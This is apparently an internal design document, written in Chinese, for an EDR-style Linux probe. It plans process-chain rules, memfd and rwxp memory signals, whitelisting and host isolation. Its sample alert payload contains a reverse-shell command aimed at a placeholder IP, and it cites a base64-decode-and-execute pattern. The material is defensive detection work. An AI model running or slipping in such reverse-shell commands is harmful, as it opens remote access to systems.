# Linux 探针检测能力增强 · 总体设计

> 日期：2026-12-24
> 状态：**设计阶段**，尚未编码
> 前置阅读：`review_2026-12-23_产品功能审视.md`、`CHANGELOG.md` 探针 3.2.3 节

---

## 一、这份设计要解决什么

### 1.1 一句话结论

当前系统在 Linux 上是**「端点可见性系统」而非 EDR**：采集齐全（进程/网络/主机/流量/软件/登录/取证），
但**除命令审计外没有任何检测**。差距不在功能多少，而在一条断掉的链路。

### 1.2 断点在哪（代码证据）

| 事实 | 位置 | 含义 |
|---|---|---|
| `ReportAlert` **全仓零调用方** | `main.go:586` 定义，grep 无其他引用 | 告警上报通道建好了，没人往里送 |
| 父进程 `PPID` **采集了但没上报** | `collect_basic.go:83` 有字段、`:133` 有解析、`:227` 有赋值；`main.go:276-287` 组装 items 时**漏了** | 没有 PPID 就还原不出进程树，行为检测失去地基 |
| 服务端**已在读 `parent` 字段**，探针从未发送 | `AlertService:1222` `appendPart(sb, "父进程", data.get("parent"))` | 契约早就留好了，端侧没填 |
| 进程检测只做「单进程命令行正则」 | `audit.go:349 ScanProcOnce` → `processCommand(p.Cmdline, p.PID)` | 只看单个进程的命令行，不看「谁生了谁」 |
| 内存信号完全空白 | 无 `maps`/`memfd` 采集 | 无文件攻击、内存马无法发现 |
| `ISOLATE` 指令只有模型没有执行 | `ResponseCommand.java:13` 注释、探针 `main.go:523-545` switch 无此分支 | 前端点「隔离」什么也不会发生 |

**共同模式**：这三处（`ReportAlert` / `ppid` / `parent`）都不是「能力没做」，而是
**「接口留了、数据没接」**。这比功能缺失更隐蔽——代码看起来完整，测试也能过，
就是没有效果。与 v2.19.1 修的 `asset-user` 403（`agentIdMatchesPath` 里 asset-user
分支成死代码）是同一类缺陷。

### 1.3 设计目标（按优先级）

1. **P0 补检测**：让 Linux 具备进程链行为检测 + 内存异常信号检测，结果走通 `ReportAlert`
2. **P0 补地基**：上报 `ppid`，使服务端与探针都具备还原进程树的能力
3. **P1 可度量**：ATT&CK 覆盖度统计，把「我们有检测」变成可查证的数字
4. **P1 可响应**：实现 `ISOLATE` / 隔离自动解除，闭环处置

### 1.4 明确不做

- **不自研内存扫描引擎**（YARA 式内存特征匹配）。理由见 §6.1。
- **不引入 eBPF**。理由见 §6.2。
- **不引入第三方 Go 依赖**。零依赖三架构（amd64/arm64/loong64）是最大部署优势，
  日志轮转（3.2.3）已经按这个原则自实现，检测引擎继续遵守。
- **不追求规则数量**。业界共识：误报率 >5% 的规则应退役；SANS 数据显示 SOC 告警 90% 是误报。
  规则越多越吵，最后没人看——**比没有检测更糟**。

---

## 二、总体架构

### 2.1 分层视图

```
┌─────────────────────── 探针（Go，单二进制三架构）───────────────────────┐
│                                                                        │
│  采集层（已有）          检测层（本次新增）        上报层（已有，待接通）│
│  ┌──────────────┐      ┌─────────────────┐      ┌──────────────────┐  │
│  │ proc.Collect │─────▶│ 进程链检测       │      │ ReportAlert      │  │
│  │ 每 10s 轮询   │      │ chainDetector   │─────▶│ （已有，零调用方）│  │
│  │ 含 pid/ppid/ │      │                 │      │  ↓ 阈值过滤      │  │
│  │ cmdline/exe  │      │ 内存信号检测     │      │ ALERT 事件       │  │
│  └──────────────┘      │ memSigDetector  │      └──────────────────┘  │
│                        └─────────────────┘              │              │
│  ┌──────────────┐              ▲                        │              │
│  │ audit.Run    │──────────────┘                        │              │
│  │ 命令审计（已有）│  复用同一规则模型                    │              │
│  └──────────────┘                                       │              │
└─────────────────────────────────────────────────────────┼──────────────┘
                                                          │ HTTPS
┌───────────────────────── 服务端 ────────────────────────┼──────────────┐
│                                                          ▼              │
│  threat-service                                    policy-service      │
│  ┌────────────────────────────────┐          ┌──────────────────────┐ │
│  │ generateRuntimeAlert（已就绪） │          │ ResponseCommand      │ │
│  │ 消费 {type,severity,rule_name, │          │ +ISOLATE 执行分支    │ │
│  │      mitre}                    │          └──────────────────────┘ │
│  │                                │                       │            │
│  │ 新增：ATT&CK 覆盖度聚合        │                       │            │
│  └────────────────────────────────┘                       │            │
│                     │                                      │            │
│                     ▼                                      ▼            │
│  前端：告警列表（已支持 mitre 展示）   终端详情：隔离状态 + 自动解除倒计时 │
└─────────────────────────────────────────────────────────────────────────┘
```

### 2.2 为什么检测挂在已有的 10 秒轮询上，而不是新开循环

这是本设计最重要的架构决策，理由有三：

1. **数据已经在手**：`ScanProcOnce`（`audit.go:349`）每 `command_interval`（默认 10s）调
   `proc.Collect()` 一次，拿到的就是 `[]processEntry`——含 pid、ppid、cmdline、exe、username。
   新开循环等于同一份数据再采一遍，白白多一次 `/proc` 遍历。
2. **去重机制已存在**：`procScan.seen`（`audit.go:361`）按 `pid|cmdline` 去重，
   保证同一进程只判定一次。这正是检测需要的语义。
3. **没有第二个频率是对的**：`asset_interval=60s` 太慢（60 秒足够攻击者完成提权）；
   另设 5s 则 `Collect` 开销翻倍。10s 是已调优的折中。

**结论**：在 `ScanProcOnce` 内增加一次「检测分发」，把 `processEntry` 同时喂给
命令审计（现状）和新增的链检测/内存检测。**不新增 Goroutine，不新增采集。**

---

## 三、检测引擎设计

### 3.1 统一的规则模型（关键：一套模型两处复用）

现有 `commandRule`（`audit.go:17-24`）字段设计是对的，只是绑定在「命令行正则」这一种匹配上：

```go
type commandRule struct {
    ID, Name, Level, Mitre, Action string
    Pattern *regexp.Regexp
}
```

**设计决策**：抽出 `rule` 接口，让命令规则与进程链规则共用一套分级/阈值/上报逻辑。

```go
// 检测规则统一接口。新增检测维度只实现这个接口，不再各自写阈值判断与上报。
type detectRule interface {
    ID() string
    Level() string        // LOW/MEDIUM/HIGH/CRITICAL
    Mitre() string
    Action() string       // ALERT / BLOCK
    // Match 返回是否命中，以及可解释的证据（写进 description，供分析师研判）
    Match(ctx *procContext) (bool, string)
}
```

**收益**：`ReportAlert` 的 `policy.AlertMinLevel()` 阈值过滤、`severityOrder` 排序、
`ALERT` 事件封装全部复用，新增检测维度**不需要碰上报层**。

### 3.2 进程链检测（P0 核心）

#### 3.2.1 判定模型

不引入「行为基线学习」（那是 ML 范畴，误报治理成本高）。采用**确定性父子链白名单+黑名单**：

```
对每个新出现的进程 P：
  1. 用 P.PPID 在快照中查父进程（同一次 Collect 的 map）
  2. 父进程查不到 → 记录为 orphan，不判定（容器/瞬时进程常见，避免误报）
  3. 取 (父进程名, P 名) 二元组，匹配链规则
```

**为什么用二元组而不是完整进程树**：完整树需要跨多次采集维护状态（父进程可能已退出），
复杂度和误报都高。二元组（`nginx → sh`）已能覆盖绝大多数 Web 提权、WebShell 执行场景，
且判定是纯函数、易测试。

**为什么父进程查不到不判定**：`/proc` 轮询必然漏掉「生成子进程后立即退出」的父进程
（如 `sh -c`）。这类 orphan 在容器、systemd、cron 中极常见。**宁可漏报也不制造噪声**，
这是 §1.4「不追求规则数量」的直接体现。

#### 3.2.2 初始规则集（与命令审计规则同源同风格）

复用 `audit.go:40-50` 的 `builtinRuleDefs` 风格，新增链规则：

| ID | 父进程 | 子进程 | 分级 | MITRE | 场景 |
|---|---|---|---|---|---|
| `CHAIN-WEB-SHELL` | nginx/httpd/apache2/php-fpm | sh/bash/dash/perl/python | CRITICAL | T1190 → T1059.004 | Web 服务直接拉起 shell，WebShell 典型特征 |
| `CHAIN-DB-SHELL` | mysqld/postgres/mongod/redis-server | sh/bash | CRITICAL | T1190 → T1059.004 | 数据库进程拉 shell（UDF 提权、`\!` 逃逸） |
| `CHAIN-MAIL-SHELL` | postfix/dovecot/exim | sh/bash | HIGH | T1190 | 邮件服务提权 |
| `CHAIN-OFFICE-SHELL` | *office*/*wps*/evince | sh/bash/python | HIGH | T1204.002 | 文档阅读器执行脚本 |
| `CHAIN-JAVA-SHELL` | java | /bin/(ba)?sh | MEDIUM | T1059 | 应用服务器被植马后执行命令（**需配白名单，见 §3.4**） |
| `CHAIN-SSH-NOSHELL` | sshd | 非 shell 类程序 | MEDIUM | T1059 | 登录后直接跑二进制而非 shell（少见但可疑） |

**分级理由**：CRITICAL 给「正常业务绝不会这样」的组合（nginx 生 bash 没有正当理由）；
MEDIUM 给「可能是运维但更可能是攻击」的组合（java 生 bash 在部署脚本里会出现）。

#### 3.2.3 与命令审计的协同，而非重复

命令审计（`processCommand`）判的是**命令行内容**（`curl ... | sh`）；
链检测判的是**进程关系**（`nginx → sh`）。两者互补：

- 攻击者用 `sh -c "$(echo cmV2... | base64 -d)"`：命令行规则命中 `LINUX-BASE64-EXEC`，
  链规则也命中 `CHAIN-WEB-SHELL` → 两条告警，**但应合并为一条**（见 §3.5 去重）
- 攻击者用已编译的 ELF 马：命令行规则**不命中**（没有可疑关键字），链规则**命中** → 这是链检测的独有价值

### 3.3 内存异常信号检测（P0，但只做「间接信号」）

#### 3.3.1 三条低成本高价值信号

不做内存内容扫描，只读 `/proc/<pid>/` 下的元数据文件——**零额外权限、零性能负担**：

| 信号 | 数据源 | 判据 | 覆盖的攻击 | MITRE |
|---|---|---|---|---|
| **可执行文件已删除** | `/proc/<pid>/exe` 的 `(deleted)` 标记 | 仍活着但二进制已从磁盘删除 | 落地即删的载荷 | T1027.009 |
| **memfd / shm 可执行段** | `/proc/<pid>/maps` | 段名含 `memfd:` 或 `/dev/shm/` 且权限含 `x` | 无文件内存马（`memfd_create` 载荷） | T1620 |
| **rwxp 段** | `/proc/<pid>/maps` | 存在同时可写且可执行的段 | 代码注入、Shellcode | T1055 |

#### 3.3.2 实测修正：memfd 段**带路径**，不是匿名段

设计初稿写的判据是「`rwxp` 段且路径为空」——**这个判据抓不到 memfd 载荷**。
用 `memfd_create` + `mmap(PROT_EXEC)` 实测（Linux 5.x、Go 1.21）：

```
fd 链接形态: /memfd:payload (deleted)
maps 段:     7879d38c9000-7879d38ca000 rwxp 00000000 00:01 4097   /memfd:payload (deleted)
                                                    ↑ 第 6 个字段有路径，不是匿名段
rwxp 匿名段=0   rwxp 有路径段=1
```

**结论**：memfd 载荷的 `rwxp` 段**第 6 字段带 `/memfd:xxx (deleted)`**。
若按「路径为空」判定，`anonExec` 恒为 0，**整个信号失效且不报错**——
又是一个「看着在工作、实际什么都没抓」的假功能。

修正后的判据（三条独立、互不依赖）：

```go
// 逐行解析 /proc/<pid>/maps，字段：addr perms offset dev inode [pathname]
func scanMaps(path string) (memfdExec bool, rwxpExec bool) {
    for _, line := range lines {
        f := strings.Fields(line)
        if len(f) < 5 {
            continue
        }
        perms := f[1]                       // 如 rwxp / r-xp / r--p
        if !strings.Contains(perms, "x") {
            continue
        }
        name := ""
        if len(f) >= 6 {
            name = f[5]                     // 可能含空格，实测不需要额外拼接
        }
        // 信号一：memfd 或 /dev/shm 下的可执行映射
        if strings.Contains(name, "memfd:") || strings.HasPrefix(name, "/dev/shm/") {
            memfdExec = true
        }
        // 信号二：同时可写可执行（w 和 x 都在）
        if strings.Contains(perms, "w") {
            rwxpExec = true
        }
    }
    return
}
```

**为什么 `rwxp` 单独作为一条信号**：JIT 编译器（Java/V8/PyPy）会产生合法 `rwxp` 段，
所以这一条**误报率明显高于前两条，默认 `MEDIUM` 且默认关闭**（见 §3.4 白名单与 §9 决策点）。
前两条（`memfd`、`(deleted) exe`）在正常业务中极罕见，默认 `HIGH`。

#### 3.3.3 `(deleted)` 信号在现有代码里已经采到，但被丢掉了

`collect_basic.go:214-216` 已经在处理 `(deleted)` 后缀，但**只是把它从路径里剥掉**：

```go
exe, _ := os.Readlink(fmt.Sprintf("/proc/%d/exe", pid))
if strings.HasSuffix(exe, " (deleted)") {
    exe = strings.TrimSuffix(exe, " (deleted)")   // ← 剥离后信息丢失了
}
```

`forensic.go:314` 也只在取证扫描里用了一次（`/tmp/`、`/dev/shm/`、`(deleted)` 作为可疑路径特征）。

**改法**：`processEntry` 增加 `ExeDeleted bool` 与 `MemfdExec bool` 两个布尔字段，
采集时保留判定结果，检测层消费。**不改变原有 `Path` 字段语义**（避免影响资产指纹）。

#### 3.3.3 为什么这三条比内存扫描划算

业界数据：20% 的恶意软件能绕过杀软静态检测；内存驻留项（远控模块）开发成本更高、
特征更不易变。但**完整内存扫描引擎需要**：

- 持续跟进对抗手法（Heaven's Gate、process hollowing、reflective DLL、直接系统调用）
- 每个手法都要端到端验证，是长期运营能力而非一次性开发
- 国产厂商已有成熟积累（奇安信六合用六种异构检测技术对 CS/Sliver/Havoc 达 98%+）

`rwxp` + `memfd` + `(deleted)` 三条信号能覆盖**相当比例**的无文件攻击，成本约 100 行代码。
这是典型的「80% 收益 / 5% 成本」取舍。

### 3.4 白名单机制（误报治理的前提）

**没有白名单的检测引擎一定会被关掉**。设计三层：

1. **内置白名单**：开发/运维常见组合（`java → bash` 在容器 entrypoint、`make → sh`）。
   硬编码在探针内，随版本更新。
2. **策略下发白名单**：服务端 `policy` 增加 `detect.whitelist` 段，
   支持按 `父进程名:子进程名` 或 `进程路径正则` 配置，探针拉取后合并。
   **这是运维在现网调优的唯一手段**，必须做。
3. **抑制窗口**：同一 `(agentId, ruleId, 进程路径)` 在 N 分钟内只报一次
   （默认 30 分钟），复用 `audit.go` 已有的 `dedup map[string]time.Time` 机制。

### 3.5 告警聚合（避免「一个攻击十条告警」）

一次 WebShell 利用会同时触发：`CHAIN-WEB-SHELL` + `LINUX-BASE64-EXEC` + `LINUX-CRONTAB-PERSIST`。
若各报一条，分析师看到 3 条独立告警，无法感知「这是一次攻击」。

**设计**：探针侧不聚合（缺全局视角），在**服务端**用现有归并机制（`AlertService:551`，
按 `agent + threatType + title` 归并）扩展为：

```
归并键：(agentId, 5 分钟窗口内)
聚合依据：是否存在共同实体（pid / exe 路径 / 命令行哈希）
呈现：主告警 + 「关联 N 条」展开
```

**注意**：现有归并键不含时间窗口，是「全时段同类型归并」。加入窗口是新行为，
需要确认不破坏 v2.19.0 已上线的归并视图（**这是 P1 阶段要单独验证的点**）。

---

## 四、数据契约

### 4.1 探针 → 服务端：告警事件（复用已有结构，零改动）

`ReportAlert` 已封装此契约，服务端 `generateRuntimeAlert`（`AlertService:1153`）已能消费：

```json
{
  "type": "CHAIN_WEB_SHELL",          // 新：链检测类型
  "severity": "CRITICAL",
  "rule_name": "Web 服务拉起 Shell",
  "mitre": "T1190,T1059.004",
  "process": "/bin/bash",
  "parent": "nginx(pid 1234)",        // ← 服务端已支持读取，探针从未发过
  "cmd": "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
  "user": "www-data"
}
```

**关键发现（省掉一处后端改动）**：`buildAlertDescription`（`AlertService:1217`）
**已经会读 `parent` 字段**：

```java
appendPart(sb, "父进程", text(data.get("parent"), null));   // AlertService:1222
```

而探针从未发送过 `parent`。这与 `ppid`、`ReportAlert` 是同一类问题——
**服务端契约早就留好了，端侧没填**。

**结论**：进程链检测只需要探针补 `parent` 字段，**后端 `AlertService` 一行都不用改**。
这比原计划（新增 `evidence` 分支）更省。

> 项目里这类「契约已备、端侧未填」已出现三次（`ReportAlert` 零调用、
> `ppid` 采集未上报、`parent` 服务端已读探针未发）。
> 建议阶段一完成后做一次全仓字段对拍，把同类缺口一次性清掉。

### 4.2 进程资产上报：补 `ppid`

`main.go:276-287` 的 items 增加两个字段：

```go
"ppid":       p.PPID,        // 已采集未上报
"exeDeleted": p.ExeDeleted,  // 新增
```

**兼容性**：服务端 `Event` 的 `eventData` 是 JSON 文本，加字段不影响存量解析。
前端资产详情若需展示进程树，另议（本期不做）。

---

## 五、服务端改动

### 5.1 ATT&CK 覆盖度统计（P1，最便宜的可信度建设）

**现状**：`alert` 表无 `mitre` 列，MITRE 信息埋在 `raw_event` JSON 里。
`audit.go:211` 上报了 `mitre` 字段，但全仓无任何汇总。

**设计**：

```
GET /api/v1/threat/coverage?days=30
→ {
    "total": 14,                        // 覆盖的技术数
    "byTactic": { "TA0002": 5, ... },   // 按战术分组
    "techniques": [
      { "id": "T1059.004", "name": "Unix Shell", "alertCount": 23, "lastSeen": "..." }
    ],
    "missingHighValue": ["T1003", "T1055", "T1071"]   // 高危但未覆盖
  }
```

**实现要点**：

- 从 `raw_event` JSON 提取 `mitre`——**MySQL 8 支持 `JSON_EXTRACT`**，
  但已有 271 条 `raw_event` 格式不一，建议**新增 `alert.mitre` 列**并在生成告警时写入，
  历史数据用一次性迁移脚本回填
- `missingHighValue` 需要一份内置的重点技术清单（选 15-20 个高频 ATT&CK 技术）

**为什么不放前端算**：跨全部告警的分组统计必须下推数据库，前端拿分页数据算不出真值
（这就是 v2.19.2 IP 筛选那个坑的同类问题——**统计口径必须与数据源同层**）。

### 5.2 ISOLATE 执行（P1）

`ResponseCommand.java:13` 注释里有 `ISOLATE`，`AgenticEngine:567` 也会返回，
但探针 `main.go:523-545` 的 switch 无此分支 → **点了没反应**。

**设计**：

```
探针侧 ISOLATE 实现（Linux）：
  1. 记录当前 iptables/nftables 规则快照（回滚用）
  2. 插入两条规则：
     - 放行 到网关 IP:8000 的出站（保住上报通道，否则隔离后失联，无法解除）
     - 拒绝 其它所有出站
  3. 启动 TTL 计时（默认 30 分钟），到期自动移除规则
  4. 心跳中增加 isolation: {active, since, expiresAt} 供前端展示
```

**三条硬约束**（业界共识：高危动作要可逆、低误伤、留人审闸门）：

1. **必须放行网关**：否则隔离即失联，无法远程解除——这是最容易踩的坑
2. **必须自动过期**：防止运维忘了解除导致终端永久断网
3. **必须双人审批**（服务端）：`ResponseCommand` 增加 `approvedBy` 字段，
   ISOLATE 类指令要求两个不同管理员确认。参考业界教训：防护平台一次误操作能拖垮全部门店收银终端。

---

## 六、为什么不选另外两条路

### 6.1 为什么不自研内存扫描引擎

| 维度 | 自研完整内存扫描 | 本设计的间接信号 |
|---|---|---|
| 开发成本 | 数月（需跟进每种注入手法的内存布局） | 约 100 行 |
| 运营成本 | 需持续跟进新对抗手法，否则快速失效 | 信号是结构性的，不随手法变形失效 |
| 能力 | 可精确识别家族（CS/Sliver/Havoc） | 只判「有异常」不判「是什么」 |
| 误报 | 需大量样本调优 | 低（`rwxp` 匿名段本身罕见） |

**结论**：间接信号覆盖「发现异常」这个最核心的需求；「识别家族」交给云端沙箱/情报
（已有大模型与沙箱能力，本轮不展开）。

### 6.2 为什么不引入 eBPF

| 约束 | 说明 |
|---|---|
| 内核版本 | eBPF 需 ≥4.4（完整特性需 ≥5.8），麒麟 V10 早期版本内核偏低 |
| 架构支持 | loong64 的 eBPF 支持不成熟，会破坏「一个二进制跑所有麒麟机器」 |
| 部署复杂度 | BTF/CO-RE 缺失时需编译内核头，与「零依赖」冲突 |
| 收益 | `/proc` 10s 轮询对政企办公终端足够；eBPF 的毫秒级可见性收益在**服务器**场景才明显 |

**已有设计是对的**：`capabilities.commandAudit` 三处自洽（心跳/取证/`--doctor`）
如实报告降级状态，运维知道自己在什么能力水平上。**不要为了技术先进性破坏这个诚实性**。

---

## 七、分阶段交付

### 阶段一（P0，建议优先）：补地基 + 补检测

| 改动 | 文件 | 预估 |
|---|---|---|
| `ppid` / `exeDeleted` 上报 | `main.go:276-287` | 5 行 |
| `processEntry` 加 `ExeDeleted`/`MemfdExec` | `collect_basic.go:81-91, 214-216` | 20 行 |
| 规则接口 `detectRule` + 复用上报 | `audit.go` 抽接口 | 60 行 |
| 进程链检测器 `chainDetector` | 新文件 `detect_chain.go` | 180 行 |
| 内存信号检测器 `memSigDetector` | 新文件 `detect_mem.go` | 120 行 |
| 挂到 `ScanProcOnce` 分发 | `audit.go:349-387` | 15 行 |
| 策略白名单下发 | `policy.go` + `config.go` | 60 行 |
| 测试 `detect_chain_test.go` 等 | 新文件 | 300 行 |

**后端改动：0 行**。`parent` 字段服务端已读（`AlertService:1222`），
告警落库、阈值过滤、列表展示全部现成。

**验收标准**（每条都必须能在旧代码上变红）：
1. `nginx → bash` 命中 `CHAIN-WEB-SHELL`，且 `parent` 字段含父进程 pid
2. 父进程已退出的 orphan **不**命中（防误报）
3. 白名单内的 `java → bash` **不**命中
4. `(deleted)` 可执行文件命中；正常进程不命中
5. **memfd 载荷命中**：用 `memfd_create` + `mmap(PROT_EXEC)` 造真实载荷，断言 `MemfdExec=true`
   （**这条必须用真实 memfd 验证，不能用「匿名 rwxp」替代**——见 §3.3.2 实测修正）
6. `rwxp` 段命中；纯 `r-xp` 不命中；且 JIT 进程（Java）能通过白名单排除
7. 同一规则同进程 30 分钟内只报一次
8. `alert.minLevel=HIGH` 时 MEDIUM 规则被过滤（复用现有阈值逻辑）

### 阶段二（P1）：可度量 + 可响应

| 改动 | 说明 |
|---|---|
| `alert.mitre` 列 + 回填迁移 | 覆盖度统计的数据基础 |
| `GET /threat/coverage` | 覆盖度聚合 |
| 前端 ATT&CK 热力矩阵 | 放合规页 |
| `ISOLATE` 探针执行 | iptables + 放行网关 + TTL |
| `ResponseCommand.approvedBy` | 双人审批 |

### 阶段三（P2，可选）：勒索外泄检测

用已有 TRAFFIC + DNS 数据做「单位时间异常外联量」规则。
理由：2025 年只窃不加密已成主流（文件加密比例从 70% 降到 50%），
补诱饵文件的价值低于做外泄检测。**此项需单独立项**，不在本轮范围。

---

## 八、风险与对策

| 风险 | 影响 | 对策 |
|---|---|---|
| **误报导致运维关掉检测** | 致命——比没有检测更糟 | 阶段一必须先做白名单（§3.4），上线前用真实业务机器跑 1 周只告警不阻断 |
| **判据凭想象写，实际抓不到** | 假功能，且不报错 | §3.3.2 已踩一次（memfd 段带路径、不是匿名段）。**每条检测判据都必须先在真实环境验证形态，再写规则**；验收断言必须用真实构造的载荷，不能用「等价条件」替代 |
| `proc.Collect` 频率被调高 | CPU 占用上升 | 检测复用同一份快照，**不新增采集**；`command_interval` 下限 5s 保持不变 |
| orphan 进程漏报 | 漏掉 `sh -c` 类攻击 | 明确接受：命令审计（`auditd` 路径）能兜住命令行内容，两者互补 |
| `alert.mitre` 迁移影响存量 | 271 条历史数据 | 加列不影响读写；回填脚本幂等，可重复执行 |
| ISOLATE 隔离后失联 | 终端永久断网 | 强制放行网关 IP + TTL 自动解除 + 双人审批 |
| JIT 进程产生合法 `rwxp` | rwxp 规则误报 | 该规则默认 `MEDIUM` 且**默认关闭**，需显式开启并配白名单 |
| loong64 上 `/proc/<pid>/maps` 格式差异 | 内存信号失效 | `--doctor` 增加 `memSignal: true/false` 探测，不支持的架构如实报降级 |

---

## 九、待确认的决策点

1. **检测结果是否要「阻断」还是只「告警」**？
   建议阶段一只告警。阻断需要服务端下发 `Action=BLOCK` + 探针 `SIGKILL`，
   风险远高于检测，应单独评审。

2. **`CHAIN-JAVA-SHELL` 默认是否启用**？
   Java 应用生 bash 在容器 entrypoint、部署脚本中常见，默认启用可能一开始就误报。
   建议**默认关闭，文档说明如何开启**。

3. **ATT&CK 覆盖度的「重点技术清单」由谁定**？
   建议按 MITRE ATT&CK v18 的 Linux 相关技术取前 20，写死在服务端常量里。

---

## 十、与业界实践的对应

| 设计选择 | 业界依据 |
|---|---|
| 检测复用在 10s 轮询上，不新增采集 | 华为 EDR：单终端 <20MB/天、CPU <1%，靠「去噪」而非「多采」 |
| 只做间接内存信号，不自研扫描引擎 | 奇安信/深信服已把内存检测做成长期运营能力，自研 ROI 极低 |
| 强制白名单 + 抑制窗口 | 业界共识：误报率 >5% 的规则应退役；SANS：90% 告警是误报 |
| 不做完整进程树，只做二元组 | 华为用「威胁溯源图」是图计算路线，需要云端算力；端侧二元组是轻量折中 |
| 高危动作双人审批 + TTL | 业界教训：防护平台误操作可拖垮全部门店 |
| 覆盖度下推数据库统计 | 统计口径必须与数据源同层（本项目 v2.19.2 已踩过「展示与筛选不同源」的坑） |
